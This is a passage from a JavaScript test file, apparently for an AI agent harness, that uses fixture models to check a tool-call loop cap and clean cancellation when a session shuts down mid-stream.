    lastHadTools = Boolean(context.tools?.length);
    const finalMsg = context.tools?.length
      ? {
          role: "assistant",
          api: "anthropic-messages",
          provider: "fixture",
          model: "side-r",
          stopReason: "toolUse",
          usage: { input: 1, output: 1, totalTokens: 2 },
          content: [{ type: "toolCall", id: `loop-${loopCalls}`, name: "list_dir", arguments: {} }],
        }
      : {
          role: "assistant",
          api: "anthropic-messages",
          provider: "fixture",
          model: "side-r",
          stopReason: "stop",
          usage: { input: 1, output: 1, totalTokens: 2 },
          content: [{ type: "text", text: "Final synthesis after cap" }],
        };
    async function* gen() {
      yield { type: "done", message: finalMsg };
    }
    const stream = gen();
    stream.result = async () => finalMsg;
    return stream;
  };
  const capReply = await run(ctx, "side", "loop until cap");
  assert.equal(loopCalls, 9);
  assert.equal(lastHadTools, false);
  assert.match(capReply, /Final synthesis after cap/);
});

test("side question returns Cancelled cleanly if session_shutdown fires mid-stream with stale ctx", async t => {
  const { ctx, pi, events, dir } = harness(t);
  let stale = false;
  const uiBacking = ctx.ui;
  Object.defineProperty(ctx, "hasUI", { get: () => { if (stale) throw new Error("stale ctx"); return true; } });
  Object.defineProperty(ctx, "ui", { get: () => { if (stale) throw new Error("stale ctx"); return uiBacking; } });
  const models = [{ id: "side-stale", provider: "fixture", api: "openai", contextWindow: 8192, maxTokens: 4096, cost: { input: 0, output: 0 } }];
  ctx.model = models[0];
  ctx.scopedModels = [];
  ctx.modelRegistry = {
    getAvailable: () => models,
    streamSimple: (_model, _context, callOpts) => {
      async function* gen() {
        await new Promise((_res, rej) => {
          callOpts.signal.addEventListener("abort", () => rej(new Error("aborted")));
        });
      }
      return gen();
    },
  };
  const opts = parseHarness({ models: { mode: "off", side: true, title: false, roles: { side: "fixture/side-stale" } } }).models;
  const run = installModels(pi, opts, { adaptiveBaseDir: join(dir, "unused") });
  const inflight = run(ctx, "side", "interrupt by shutdown");
  await new Promise(resolve => setTimeout(resolve, 15));
  stale = true;
  events.session_shutdown();
  await assert.rejects(inflight, /^Error: Cancelled$/);
});
